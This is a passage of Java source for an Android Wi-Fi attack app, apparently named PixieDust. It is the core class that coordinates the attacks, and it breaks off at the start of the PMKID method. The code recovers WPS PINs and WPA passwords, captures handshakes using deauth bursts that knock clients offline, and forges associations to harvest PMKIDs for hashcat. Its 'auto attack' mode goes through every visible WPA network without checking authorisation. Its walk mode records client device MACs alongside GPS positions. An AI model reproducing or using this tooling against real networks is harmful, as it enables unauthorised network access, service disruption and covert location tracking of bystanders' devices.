package ma.pixiedust.app.core;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.hardware.usb.UsbDevice;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.DocumentsContract;
import android.provider.MediaStore;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import org.json.JSONArray;
import org.json.JSONObject;

import ma.pixiedust.app.R;
import ma.pixiedust.app.core.Data.AccessPoint;
import ma.pixiedust.app.core.Data.AutoOutcome;
import ma.pixiedust.app.core.Data.Capture;
import ma.pixiedust.app.core.Data.Crack;
import ma.pixiedust.app.core.Data.DriverOverride;
import ma.pixiedust.app.core.Data.DriverStep;
import ma.pixiedust.app.core.Data.ScanOutcome;
import ma.pixiedust.app.core.Data.Stage;
import ma.pixiedust.app.core.Data.Verify;
import ma.pixiedust.app.service.AttackService;
import ma.pixiedust.app.usb.UsbOtg;

/**
 * Owns the engine session and the observable UI state.
 *
 * <p>All hardware/Python work happens on one background thread ({@code engine}),
 * so two operations can never touch the adapter at the same time. State is
 * published to the main thread and screens re-read it from {@link #snapshot()}
 * style getters after {@link Listener#onState()}.
 */
public final class Repo {

    public interface Listener {
        void onState();
    }

    public interface DriverTestListener {
        void onSteps(List<DriverStep> steps);
    }

    public interface SelfTestListener {
        void onSelfTest(Bridge.SelfTest result);
    }

    private static final Pattern SUGGESTED = Pattern.compile("suggested:\\s*([^)]+)");

    private final Context context;
    private final Prefs prefs;
    private final UsbOtg usb;
    private final Bridge bridge = new Bridge();
    private final HistoryStore history;
    private final WalkStore walkStore;
    private final Object walkLock = new Object();

    private final ExecutorService engine = Executors.newSingleThreadExecutor(r -> {
        Thread thread = new Thread(r, "pixie-engine");
        thread.setDaemon(true);
        return thread;
    });
    private final ExecutorService autoExecutor = Executors.newSingleThreadExecutor(r -> {
        Thread thread = new Thread(r, "pixie-auto");
        thread.setDaemon(true);
        return thread;
    });
    private final Handler main = new Handler(Looper.getMainLooper());
    private final List<Listener> listeners = new CopyOnWriteArrayList<>();

    // ------------------------------------------------------------------- state
    public final List<String> logs = new ArrayList<>();
    public volatile List<AccessPoint> accessPoints = new ArrayList<>();
    /**
     * How many consecutive scans missed each carried-over BSSID. A faint AP is
     * kept for one pass so it stops blinking, then dropped for good.
     */
    private final Map<String, Integer> misses = new HashMap<>();
    /** Live clients per BSSID, refreshed from the Python snapshots every ~0.5 s. */
    public volatile Map<String, List<Data.Client>> liveClients = Collections.emptyMap();
    public volatile boolean scanning;
    public volatile boolean attacking;
    public volatile boolean capturing;
    public volatile Data.Handshake handshake;
    /** BSSID the stored handshake belongs to, so another network never shows it. */
    public volatile String handshakeBssid = "";
    /** True once the saved handshake has been announced on screen. */
    public volatile boolean handshakeAnnounced;
    public volatile boolean harvestingPmkid;
    public volatile Data.Pmkid pmkid;
    /** BSSID the stored PMKID belongs to, same rule as the handshake. */
    public volatile String pmkidBssid = "";
    /** True once the harvested PMKID has been announced on screen. */
    public volatile boolean pmkidAnnounced;
    /** One WPS/audit action at a time: it owns the radio like a capture does. */
    public volatile boolean auditing;
    /** Continuous fast GPS-tagged scan from the walk screen. */
    public volatile boolean walking;
    /** Background queue that runs one automatic WPA operation per visible network. */
    public volatile boolean autoAttacking;
    public volatile String autoStatus = "";
    private volatile boolean autoStopRequested;
    private volatile Thread autoThread;
    public volatile String walkSavedPath = "";
    private volatile WalkData.Session walkSession;
    private volatile boolean gpsFixValid;
    private volatile double gpsLat;
    private volatile double gpsLon;
    private volatile float gpsAccuracyM;
    private volatile long gpsTimeMs;
    /** Which audit action is running / produced the stored result. */
    public volatile String auditTool = "";
    public volatile String auditBssid = "";
    public volatile Data.Decloak decloak;
    public volatile Data.Pbc pbc;
    public volatile Data.EvilTwin evilTwin;
    public volatile Stage stage = Stage.USB;
    public volatile PixieError error;
    public volatile Capture capture;
    public volatile Crack crack;
    public volatile Verify verify;
    public volatile String adapterDescription = "";
    public volatile ScanOutcome lastScan;
    public volatile AccessPoint target;
    /** True once the PixieDust result has been announced on screen. */
    public volatile boolean attackAnnounced;
    public volatile int countdown = 30;
    public volatile boolean engineAvailable = true;

    private volatile boolean foreground = true;
    private volatile boolean sessionOpen;
    private volatile String sessionKey;
    private volatile DriverOverride sessionOverride;
    private volatile Future<?> running;
    private volatile String lastChannelSource = "scan";

    private final Runnable ticker = new Runnable() {
        @Override
        public void run() {
            try {
                if (foreground && !scanning && !attacking && !capturing && !harvestingPmkid
                        && !auditing && !walking && !autoAttacking) {
                    if (countdown > 0) {
                        countdown--;
                    } else {
                        countdown = prefs.refreshInterval();
                        if (prefs.autoRefresh()) {
                            UsbDevice device = usb.findAttached();
                            if (device != null && usb.hasPermission(device)) {
                                triggerScan(false);
                            }
                        }
                    }
                    fire();
                }
            } finally {
                main.postDelayed(this, 1000L);
            }
        }
    };

    public Repo(Context context, UsbOtg usb, Prefs prefs) {
        this.context = context.getApplicationContext();
        this.usb = usb;
        this.prefs = prefs;
        this.history = new HistoryStore(this.context);
        this.walkStore = new WalkStore(this.context);
        usb.setDetachListener(this::handleUsbDetached);
    }

    // ---------------------------------------------------------------- listeners

    public void addListener(Listener listener) {
        if (!listeners.contains(listener)) {
            listeners.add(listener);
        }
    }

    public void removeListener(Listener listener) {
        listeners.remove(listener);
    }

    public void start() {
        engineAvailable = bridge.isAvailable();
        main.post(ticker);
        engine.submit(this::logLibusbSelfTest);
    }

    /** Logs whether the bundled libusb loads, so a packaging problem is visible in logcat. */
    private void logLibusbSelfTest() {
        Bridge.SelfTest result = bridge.selfTest(nativeLibDir());
        if (result.ok) {
            android.util.Log.i("PixieDust", "libusb " + result.version + " loaded from " + result.lib);
        } else {
            android.util.Log.w("PixieDust", "libusb self-test failed: " + result.error);
        }
    }

    public void setForeground(boolean value) {
        foreground = value;
    }

    public void setCountdown(int seconds) {
        countdown = seconds;
        fire();
    }

    public void clearError() {
        error = null;
        fire();
    }

    // ------------------------------------------------------------- auto attack

    public void startAutoAttack() {
        if (autoAttacking || scanning || attacking || capturing || harvestingPmkid
                || auditing || walking) {
            return;
        }
        autoAttacking = true;
        autoStopRequested = false;
        autoStatus = context.getString(R.string.auto_status_start);
        error = null;
        fire();
        AttackService.start(context);
        autoExecutor.submit(this::runAutoAttack);
    }

    public void stopAutoAttack() {
        if (!autoAttacking) {
            return;
        }
        autoStopRequested = true;
        autoStatus = context.getString(R.string.auto_status_stop);
        if (attacking) {
            cancelAttack();
        }
        if (capturing) {
            cancelCapture();
        }
        if (harvestingPmkid) {
            cancelPmkidHarvest();
        }
        fire();
    }

    private void runAutoAttack() {
        autoThread = Thread.currentThread();
        boolean stopped = false;
        boolean noTargets = false;
        try {
            List<AccessPoint> targets = new ArrayList<>();
            Set<String> seen = new HashSet<>();
            for (AccessPoint ap : accessPoints) {
                if (ap == null || ap.bssid == null || ap.bssid.isEmpty()) {
                    continue;
                }
                if (ap.channel < 1 || ap.channel > 14 || ap.isHidden() || !isWpa(ap)) {
                    continue;
                }
                if (!seen.add(ap.bssid.toUpperCase(Locale.US))) {
                    continue;
                }
                if (history.knownCredential(ap.bssid) != null) {
                    continue;
                }
                targets.add(ap);
            }
            int total = targets.size();
            if (total == 0) {
                noTargets = true;
                return;
            }
            String hidden = context.getString(R.string.scan_hidden);
            for (int i = 0; i < total; i++) {
                if (autoStopRequested) {
                    stopped = true;
                    break;
                }
                AccessPoint ap = targets.get(i);
                String name = ap.displayName(hidden);
                if (history.knownCredential(ap.bssid) != null) {
                    continue;
                }

                if (ap.canAttack()) {
                    setAutoStatus(context.getString(R.string.auto_status_progress,
                            i + 1, total, name,
                            context.getString(R.string.auto_action_wps)));
                    startAttack(ap, prefs.deepMode(), prefs.liveVerify());
                    waitAutoStep(300_000L);
                    if (autoStopRequested) {
                        stopped = true;
                        break;
                    }
                    if (history.knownCredential(ap.bssid) != null) {
                        continue;
                    }
                }

                boolean pmkidSaved = false;
                if (ap.canPmkid()) {
                    setAutoStatus(context.getString(R.string.auto_status_progress,
                            i + 1, total, name,
                            context.getString(R.string.auto_action_pmkid)));
                    startPmkidAttack(ap, 20);
                    waitAutoStep(30_000L);
                    if (autoStopRequested) {
                        stopped = true;
                        break;
                    }
                    pmkidSaved = pmkidResultFor(ap.bssid)
                            && pmkid != null && pmkid.harvested && pmkid.hasFile();
                    if (history.knownCredential(ap.bssid) != null) {
                        continue;
                    }
                }

                if (!pmkidSaved && !hasHandshakeHistory(ap.bssid)) {
                    setAutoStatus(context.getString(R.string.auto_status_progress,
                            i + 1, total, name,
                            context.getString(R.string.auto_action_handshake)));
                    captureHandshake(ap, 25, true);
                    waitAutoStep(45_000L);
                    if (autoStopRequested) {
                        stopped = true;
                        break;
                    }
                }
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            stopped = true;
        } catch (Throwable t) {
            addLog("Auto attack error: " + message(t));
        } finally {
            if (attacking) {
                cancelAttack();
            }
            if (capturing) {
                cancelCapture();
            }
            if (harvestingPmkid) {
                cancelPmkidHarvest();
            }
            boolean wasStopped = stopped || autoStopRequested;
            autoThread = null;
            autoAttacking = false;
            autoStopRequested = false;
            if (noTargets) {
                autoStatus = context.getString(R.string.auto_none);
            } else {
                autoStatus = context.getString(wasStopped
                        ? R.string.auto_status_stopped : R.string.auto_status_finished);
            }
            AttackService.stop(context);
            fire();
        }
    }

    private void setAutoStatus(String status) {
        autoStatus = status;
        fire();
    }

    private void waitAutoStep(long maxMs) throws InterruptedException {
        long deadline = System.currentTimeMillis() + maxMs;
        while (System.currentTimeMillis() < deadline) {
            if (!attacking && !capturing && !harvestingPmkid) {
                return;
            }
            if (autoStopRequested) {
                return;
            }
            Thread.sleep(200L);
        }
        if (autoStopRequested) {
            return;
        }
        if (attacking) {
            cancelAttack();
        } else if (capturing) {
            cancelCapture();
        } else if (harvestingPmkid) {
            cancelPmkidHarvest();
        }
        long grace = System.currentTimeMillis() + 5_000L;
        while (System.currentTimeMillis() < grace
                && (attacking || capturing || harvestingPmkid)) {
            Thread.sleep(100L);
        }
    }

    private boolean hasHandshakeHistory(String bssid) {
        if (bssid == null || bssid.isEmpty()) {
            return false;
        }
        for (HistoryStore.Entry entry : history.all()) {
            if (entry.isHandshake() && bssid.equalsIgnoreCase(entry.bssid)) {
                return true;
            }
        }
        return false;
    }

    private static boolean isWpa(AccessPoint ap) {
        String enc = ap == null || ap.encryption == null
                ? "" : ap.encryption.toUpperCase(Locale.US);
        return enc.contains("WPA");
    }

    private void fire() {
        main.post(() -> {
            for (Listener listener : listeners) {
                listener.onState();
            }
        });
    }

    private void postState() {
        for (Listener listener : listeners) {
            listener.onState();
        }
    }

    // ------------------------------------------------------------------- scans

    public void triggerScan(boolean awaitPermission) {
        if (scanning || attacking || capturing || harvestingPmkid || auditing || walking
                || autoAttacking) {
            return;
        }
        autoStatus = "";
        scanning = true;
        error = null;
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                float timeout = prefs.scanTimeout();
                if (!connectAdapter(null, awaitPermission)) {
                    return;
                }
                ScanOutcome outcome = bridge.scan(timeout, true,
                        line -> handleStreamedLog(line, null, null));
                lastScan = outcome;

                // Every access point the radio hears is listed, weak or far ones
                // included: no WPS-only filter and no signal cut-off.
                List<AccessPoint> sorted = new ArrayList<>(outcome.aps);
                // A faint network is not decoded in every pass. Carry over what
                // the previous pass saw so a distant AP does not blink out and
                // back in between scans; it disappears once two passes miss it.
                Set<String> heard = new HashSet<>();
                for (AccessPoint ap : sorted) {
                    heard.add(ap.bssid);
                    misses.remove(ap.bssid);
                }
                if (!accessPoints.isEmpty()) {
                    for (AccessPoint old : accessPoints) {
                        if (heard.contains(old.bssid)) {
                            continue;
                        }
                        Integer missed = misses.get(old.bssid);
                        int count = missed == null ? 0 : missed;
                        if (count >= 2) {
                            // Two passes without hearing it: really gone.
                            misses.remove(old.bssid);
                            continue;
                        }
                        misses.put(old.bssid, count + 1);
                        sorted.add(old);
                    }
                }
                // Strongest signal first, exactly as requested; the MAC keeps the
                // order stable between two equal readings.
                mergeKnownDeviceInfo(sorted);
                Collections.sort(sorted, (a, b) -> {
                    int bySignal = Integer.compare(b.rssi, a.rssi);
                    if (bySignal != 0) {
                        return bySignal;
                    }
                    return a.bssid.compareTo(b.bssid);
                });
                accessPoints = sorted;

                if (outcome.aps.isEmpty()) {
                    error = emptyScanError(outcome);
                } else {
                    error = null;
                }
            } catch (Throwable t) {
                closeSession();
                error = mapError(message(t));
            } finally {
                scanning = false;
                countdown = prefs.refreshInterval();
                fire();
            }
        });
        running = task;
    }

    /**
     * Keeps the vendor/model line filled on every scan: a value learned once is
     * reused when a later scan misses the WSC information element. New values
     * always win, blanks never overwrite what is already known.
     */
    private void mergeKnownDeviceInfo(List<AccessPoint> aps) {
        Map<String, String[]> rows = new HashMap<>();
        for (AccessPoint ap : aps) {
            String vendor = ap.vendor == null ? "" : ap.vendor.trim();
            String model = ap.model == null ? "" : ap.model.trim();
            if (vendor.isEmpty()) {
                vendor = prefs.knownVendor(ap.bssid);
            }
            if (model.isEmpty()) {
                model = prefs.knownModel(ap.bssid);
            }
            ap.vendor = vendor;
            ap.model = model;
            if (!vendor.isEmpty() || !model.isEmpty()) {
                rows.put(ap.bssid, new String[]{vendor, model});
            }
        }
        prefs.rememberApMeta(rows);
    }

    /** PixieDust needs WPS plus a WPA/WPA2-PSK network to derive the password. */
    private static boolean isPixieCandidate(AccessPoint ap) {
        if (ap == null || !ap.wps) {
            return false;
        }
        String enc = ap.encryption == null ? "" : ap.encryption.toUpperCase(Locale.US);
        return enc.contains("WPA");
    }

    private PixieError emptyScanError(ScanOutcome outcome) {
        if ("zero_raw_frames".equals(outcome.diagnostic)) {
            return PixieError.of(PixieError.Kind.ZERO_FRAMES, outcome.detail);
        }
        if ("no_valid_beacons".equals(outcome.diagnostic)) {
            return PixieError.noBeacons(outcome.rxFrames, outcome.detail);
        }
        return PixieError.of(PixieError.Kind.SCAN_EMPTY, outcome.detail);
    }

    // -------------------------------------------------------------------- walk

    public boolean hasGpsFix() {
        if (!gpsFixValid || !LocationMath.finite(gpsLat, gpsLon)) {
            return false;
        }
        long now = System.currentTimeMillis();
        return gpsTimeMs <= 0L || now - gpsTimeMs <= 30000L;
    }

    public double gpsLatitude() {
        return gpsLat;
    }

    public double gpsLongitude() {
        return gpsLon;
    }

    public float gpsAccuracy() {
        return gpsAccuracyM;
    }

    public void updateGps(double lat, double lon, float accuracyM, long timeMs) {
        if (!LocationMath.finite(lat, lon)) {
            return;
        }
        long now = System.currentTimeMillis();
        gpsLat = lat;
        gpsLon = lon;
        gpsAccuracyM = accuracyM > 0f ? accuracyM : 0f;
        gpsTimeMs = timeMs > 0L ? timeMs : now;
        gpsFixValid = true;
        boolean changed = false;
        synchronized (walkLock) {
            WalkData.Session session = walkSession;
            if (walking && session != null) {
                WalkData.GpsPoint last = session.path.isEmpty()
                        ? null : session.path.get(session.path.size() - 1);
                boolean add = last == null
                        || LocationMath.distanceMeters(last.lat, last.lon, lat, lon) >= 0.75
                        || gpsTimeMs - last.timeMs >= 5000L;
                if (add && session.path.size() < 20000) {
                    WalkData.GpsPoint point = new WalkData.GpsPoint();
                    point.lat = lat;
                    point.lon = lon;
                    point.accuracyM = gpsAccuracyM;
                    point.timeMs = gpsTimeMs;
                    session.path.add(point);
                    changed = true;
                }
            }
        }
        if (changed) {
            fire();
        }
    }

    public WalkData.Session walkSnapshot() {
        synchronized (walkLock) {
            return WalkData.copy(walkSession);
        }
    }

    public List<WalkData.Session> savedWalkSessions() {
        return walkStore.list();
    }

    public void startWalk() {
        if (walking || scanning || attacking || capturing || harvestingPmkid || auditing
                || autoAttacking) {
            return;
        }
        error = null;
        logs.clear();
        walkSavedPath = "";
        long now = System.currentTimeMillis();
        WalkData.Session fresh = new WalkData.Session();
        fresh.id = "walk_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date(now));
        fresh.name = new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(new Date(now));
        fresh.startedMs = now;
        WalkData.GpsPoint initial = currentWalkGps();
        if (initial != null) {
            fresh.path.add(initial);
        }
        synchronized (walkLock) {
            walkSession = fresh;
        }
        walking = true;
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                if (!connectAdapter(null, true)) {
                    walking = false;
                    return;
                }
                while (walking && !Thread.currentThread().isInterrupted()) {
                    ScanOutcome outcome = bridge.scanFast(1.5f, true, 0.08f, null);
                    applyWalkOutcome(outcome);
                    fire();
                }
            } catch (Throwable t) {
                if (walking) {
                    error = mapError(message(t));
                }
            } finally {
                walking = false;
                synchronized (walkLock) {
                    if (walkSession != null) {
                        walkSession.endedMs = System.currentTimeMillis();
                    }
                }
                saveWalkSession();
                fire();
            }
        });
        running = task;
    }

    public void stopWalk() {
        if (!walking) {
            return;
        }
        walking = false;
        bridge.cancelScan();
        fire();
    }

    private WalkData.GpsPoint currentWalkGps() {
        if (!hasGpsFix()) {
            return null;
        }
        WalkData.GpsPoint point = new WalkData.GpsPoint();
        point.lat = gpsLat;
        point.lon = gpsLon;
        point.accuracyM = gpsAccuracyM;
        point.timeMs = gpsTimeMs > 0L ? gpsTimeMs : System.currentTimeMillis();
        return point;
    }

    private void applyWalkOutcome(ScanOutcome outcome) {
        if (outcome == null) {
            return;
        }
        WalkData.GpsPoint fix = currentWalkGps();
        synchronized (walkLock) {
            WalkData.Session session = walkSession;
            if (session == null) {
                return;
            }
            session.passCount++;
            Set<String> apBssids = new HashSet<>();
            for (AccessPoint ap : outcome.aps) {
                if (ap == null) {
                    continue;
                }
                String bssid = ap.bssid == null ? "" : ap.bssid.trim().toUpperCase(Locale.US);
                if (bssid.isEmpty()) {
                    continue;
                }
                apBssids.add(bssid);
                WalkData.Track track = findOrCreateTrack(session, WalkData.KIND_AP, bssid);
                if (ap.ssid != null && !ap.ssid.trim().isEmpty()) {
                    track.name = ap.ssid;
                    track.ssid = ap.ssid;
                }
                track.bssid = bssid;
                if (ap.vendor != null && !ap.vendor.trim().isEmpty()) {
                    track.vendor = ap.vendor;
                }
                if (ap.model != null && !ap.model.trim().isEmpty()) {
                    track.model = ap.model;
                }
                if (ap.encryption != null && !ap.encryption.trim().isEmpty()) {
                    track.encryption = ap.encryption;
                }
                if (ap.channel > 0) {
                    track.channel = ap.channel;
                }
                track.bestRssi = Math.max(track.bestRssi, ap.rssi);
                track.passes++;
                if (fix != null) {
                    addWalkSample(track, fix, ap.rssi, ap.channel);
                }
            }
            for (Data.Client client : outcome.clients) {
                if (client == null) {
                    continue;
                }
                String mac = client.mac == null ? "" : client.mac.trim().toLowerCase(Locale.US);
                if (mac.isEmpty() || isGroupMac(mac)) {
                    continue;
                }
                if (apBssids.contains(mac.toUpperCase(Locale.US))
                        || findTrack(session, WalkData.KIND_AP, mac) != null) {
                    continue;
                }
                WalkData.Track track = findOrCreateTrack(session, WalkData.KIND_CLIENT, mac);
                track.name = mac;
                if (client.bssid != null && !client.bssid.trim().isEmpty()) {
                    track.bssid = client.bssid.trim().toUpperCase(Locale.US);
                    WalkData.Track apTrack = findTrack(session, WalkData.KIND_AP, track.bssid);
                    if (apTrack != null && !apTrack.name.isEmpty()) {
                        track.ssid = apTrack.name;
                    }
                }
                if (client.ssid != null && !client.ssid.trim().isEmpty()) {
                    track.ssid = client.ssid;
                }
                if (client.channel > 0) {
                    track.channel = client.channel;
                }
                track.bestRssi = Math.max(track.bestRssi, client.rssi);
                track.passes++;
                if (fix != null) {
                    addWalkSample(track, fix, client.rssi, client.channel);
                }
            }
        }
    }

    private static WalkData.Track findOrCreateTrack(WalkData.Session session, String kind, String id) {
        WalkData.Track track = findTrack(session, kind, id);
        if (track != null) {
            return track;
        }
        track = new WalkData.Track();
        track.kind = kind;
        track.id = id;
        track.name = WalkData.KIND_AP.equals(kind) ? "" : id;
        session.tracks.add(track);
        return track;
    }

    private static WalkData.Track findTrack(WalkData.Session session, String kind, String id) {
        for (WalkData.Track track : session.tracks) {
            if (track.kind.equals(kind) && track.id.equalsIgnoreCase(id)) {
                return track;
            }
        }
        return null;
    }

    private static void addWalkSample(WalkData.Track track, WalkData.GpsPoint fix,
                                      int rssi, int channel) {
        if (track.samples.size() >= 20000) {
            return;
        }
        WalkData.Sample sample = new WalkData.Sample();
        sample.lat = fix.lat;
        sample.lon = fix.lon;
        sample.accuracyM = fix.accuracyM;
        sample.timeMs = fix.timeMs;
        sample.rssi = rssi;
        sample.channel = channel;
        track.samples.add(sample);
    }

    private static boolean isGroupMac(String mac) {
        try {
            int first = Integer.parseInt(mac.substring(0, 2), 16);
            return (first & 1) != 0;
        } catch (Exception ignored) {
            return true;
        }
    }

    private void saveWalkSession() {
        WalkData.Session copy;
        synchronized (walkLock) {
            copy = WalkData.copy(walkSession);
        }
        if (copy == null || (copy.sampleCount() == 0 && copy.path.isEmpty())) {
            return;
        }
        try {
            File file = walkStore.save(copy);
            walkSavedPath = file.getAbsolutePath();
        } catch (Exception e) {
            android.util.Log.w("PixieDust", "walk session save failed: " + e.getMessage());
        }
    }

    // ------------------------------------------------------------------ attack

    public void startAttack(AccessPoint accessPoint, boolean deep, boolean autoVerify) {
        if (auditing || walking
                || (autoAttacking && Thread.currentThread() != autoThread)) {
            return;
        }
        cancelCurrent();
        target = accessPoint;
        attacking = true;
        stage = Stage.USB;
        attackAnnounced = false;
        logs.clear();
        capture = null;
        crack = null;
        verify = null;
        error = null;
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                if (accessPoint.channel < 1 || accessPoint.channel > 14) {
                    String msg = "Invalid or unknown channel ("
                            + accessPoint.channel + ") for " + accessPoint.bssid
                            + "; rescan or specify a channel between 1 and 14.";
                    addLog(msg);
                    error = PixieError.of(PixieError.Kind.INTERNAL, msg);
                    setStage(Stage.FAILED);
                    return;
                }

                addLog("Target: " + accessPoint.displayName("(hidden)")
                        + "  " + accessPoint.bssid + "  ch " + accessPoint.channel);
                setStage(Stage.USB);
                addLog("Opening the USB Wi-Fi adapter...");
                if (!connectAdapter(null, true)) {
                    setStage(Stage.FAILED);
                    return;
                }
                addLog("Adapter ready: " + adapterDescription);

                setStage(Stage.CAPTURE);
                lastChannelSource = "scan";
                addLog("Capturing M1-M3 on channel " + accessPoint.channel + "...");

                AutoOutcome outcome = bridge.autoAttack(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        defaultModes(deep),
                        deep,
                        "native",
                        35f,
                        line -> handleStreamedLog(line, null, null),
                        lastChannelSource,
                        autoVerify
                );

                scrubSecrets(outcome.crack == null ? null : outcome.crack.pin,
                        outcome.verify == null ? null : outcome.verify.psk);
                capture = outcome.capture;
                verify = outcome.verify;

                if (outcome.engineError) {
                    String detail = outcome.error != null
                            ? outcome.error
                            : (outcome.detail.isEmpty() ? "PixieDust engine error" : outcome.detail);
                    crack = null;
                    error = PixieError.of(PixieError.Kind.ENGINE, detail);
                    setStage(Stage.FAILED);
                    addLog("Engine error: " + detail);
                    return;
                }

                crack = outcome.crack;
                error = outcomeError(outcome);

                String recoveredPin = outcome.crack == null ? null : outcome.crack.pin;
                String recoveredPsk = outcome.verify == null ? null : outcome.verify.psk;
                if ((recoveredPin != null && !recoveredPin.isEmpty())
                        || (recoveredPsk != null && !recoveredPsk.isEmpty())) {
                    recordCredentials(accessPoint, recoveredPin, recoveredPsk);
                }

                if (outcome.pinRecovered && outcome.crack != null && outcome.crack.pin != null) {
                    setStage(Stage.DONE);
                    if (outcome.verify != null && outcome.verify.ok) {
                        addLog("PIN recovered in " + seconds(outcome.crack.seconds)
                                + " (mode " + safe(outcome.crack.mode) + ") and the PSK was returned.");
                    } else if ("verify_declined".equals(outcome.statusCode)) {
                        addLog("PIN recovered in " + seconds(outcome.crack.seconds)
                                + " (mode " + safe(outcome.crack.mode) + "); live verification was skipped.");
                    } else {
                        addLog("PIN recovered in " + seconds(outcome.crack.seconds)
                                + " (mode " + safe(outcome.crack.mode) + "); verification: "
                                + safe(outcome.statusCode));
                    }
                } else {
                    setStage(Stage.FAILED);
                    addLog("Stopped (" + safe(outcome.statusCode) + "): " + outcome.detail);
                }
            } catch (Throwable t) {
                addLog("Error: " + message(t));
                error = PixieError.of(PixieError.Kind.INTERNAL, message(t));
                setStage(Stage.FAILED);
            } finally {
                attacking = false;
                fire();
            }
        });
        running = task;
    }

    public void verifyPin(AccessPoint accessPoint, String pin) {
        if (accessPoint == null || pin == null || pin.isEmpty() || auditing || walking) {
            return;
        }
        attacking = true;
        setStage(Stage.VERIFY);
        error = null;
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                if (accessPoint.channel < 1 || accessPoint.channel > 14) {
                    String msg = "Invalid or unknown channel (" + accessPoint.channel + ").";
                    verify = new Verify();
                    verify.pin = pin;
                    verify.detail = msg;
                    verify.statusCode = "invalid_channel";
                    error = PixieError.verifyRejected(msg, null, "");
                    setStage(Stage.FAILED);
                    return;
                }
                addLog("One WPS transaction on " + accessPoint.bssid + " to obtain the PSK...");
                if (!sessionOpen || !usb.hasConnection()) {
                    if (!connectAdapter(null, true)) {
                        setStage(Stage.FAILED);
                        return;
                    }
                }
                Verify result = bridge.verify(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        pin,
                        lastChannelSource,
                        line -> handleStreamedLog(line, pin, null)
                );
                scrubSecrets(pin, result.psk);
                verify = result;
                if (result.ok && result.hasPsk()) {
                    recordCredentials(accessPoint, pin, result.psk);
                    error = null;
                    addLog("PSK received from the access point.");
                    setStage(Stage.DONE);
                } else {
                    addLog("No PSK returned: " + result.detail);
                    error = verifyError(result);
                    setStage(Stage.FAILED);
                }
            } catch (Throwable t) {
                Verify failed = new Verify();
                failed.pin = pin;
                failed.detail = message(t);
                failed.statusCode = "internal_error";
                verify = failed;
                error = PixieError.of(PixieError.Kind.INTERNAL, message(t));
                setStage(Stage.FAILED);
            } finally {
                attacking = false;
                fire();
            }
        });
        running = task;
    }

    // ------------------------------------------------------------------ handshake

    /**
     * Captures one WPA 4-way handshake for {@code accessPoint}. The radio monitors
     * the AP's channel continuously; when {@code deauth} is on, the same bounded
     * client deauth burst wifit3's campaign uses is sent to provoke a re-handshake.
     * The pcap is published to {@code Download/Handshake pixie} so it is visible in
     * the phone's file manager, not buried under Android/data.
     */
    public void captureHandshake(final AccessPoint accessPoint, final int timeoutSeconds,
                                 final boolean deauth) {
        if (accessPoint == null || scanning || attacking || capturing || harvestingPmkid
                || auditing || walking
                || (autoAttacking && Thread.currentThread() != autoThread)) {
            return;
        }
        capturing = true;
        handshake = null;
        handshakeBssid = accessPoint.bssid;
        handshakeAnnounced = false;
        error = null;
        logs.clear();
        // A fresh capture starts with an empty live table, so devices from an
        // earlier network never look like clients of this one.
        liveClients = Collections.emptyMap();
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                addLog("Monitor capture: " + accessPoint.bssid + "  ch " + accessPoint.channel);
                addLog(deauth
                        ? "Monitor RX stays on; a bounded deauth burst targets the clients seen on this BSSID."
                        : "Monitor RX only: no frame is transmitted and no client is disconnected.");
                if (!connectAdapter(null, true)) {
                    return;
                }
                Data.Handshake result = bridge.captureHandshake(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        Math.max(10, timeoutSeconds),
                        handshakeStagingFolder(),
                        deauth,
                        line -> handleStreamedLog(line, null, null));
                if (result.ok && result.hasFile()) {
                    publishHandshake(result);
                    recordHandshake(accessPoint, result);
                }
                handshake = result;
                if (!result.ok) {
                    error = mapError(result.error);
                } else if (!result.hasFile()) {
                    addLog("No frame captured for this BSSID: nothing was saved.");
                } else {
                    addLog((result.complete ? "Complete handshake saved: " : "Partial capture saved: ")
                            + result.displayPath());
                    if (result.hasHashFile()) {
                        addLog("hashcat -m 22000: " + result.displayHashPath());
                    }
                }
            } catch (Throwable t) {
                Data.Handshake failed = new Data.Handshake();
                failed.error = message(t);
                handshake = failed;
                error = mapError(message(t));
                addLog("Capture error: " + message(t));
            } finally {
                capturing = false;
                fire();
            }
        });
        running = task;
    }

    public void cancelCapture() {
        cancelCurrent();
        capturing = false;
        addLog("Capture stopped by the user.");
        fire();
    }

    /** True when the stored capture result belongs to {@code bssid}. */
    public boolean handshakeResultFor(String bssid) {
        return handshake != null
                && bssid != null && !bssid.isEmpty()
                && handshakeBssid != null && !handshakeBssid.isEmpty()
                && handshakeBssid.equalsIgnoreCase(bssid);
    }

    /**
     * Forgets the last capture when the capture screen opens. Every visit starts
     * clean: the saved pcap is already in the user's folder, so showing its banner
     * again on the next visit only looks like a repeated result. A capture that is
     * still running is left untouched.
     */
    public void resetHandshake() {
        if (capturing) {
            return;
        }
        if (handshake == null && (handshakeBssid == null || handshakeBssid.isEmpty())) {
            return;
        }
        handshake = null;
        handshakeBssid = "";
        handshakeAnnounced = false;
        fire();
    }

    // -------------------------------------------------------------------- pmkid

    /**
     * Harvests one PMKID from {@code accessPoint}. The engine forges an
     * association that forces AKM=PSK and reads the PMKID the AP ships in its
     * first EAPOL message. The resulting hashcat {@code WPA*01*} line is saved
     * as a {@code .hc22000} file in {@code Download/<folder>/hc22000}.
     */
    public void startPmkidAttack(final AccessPoint accessPoint, final int timeoutSeconds) {
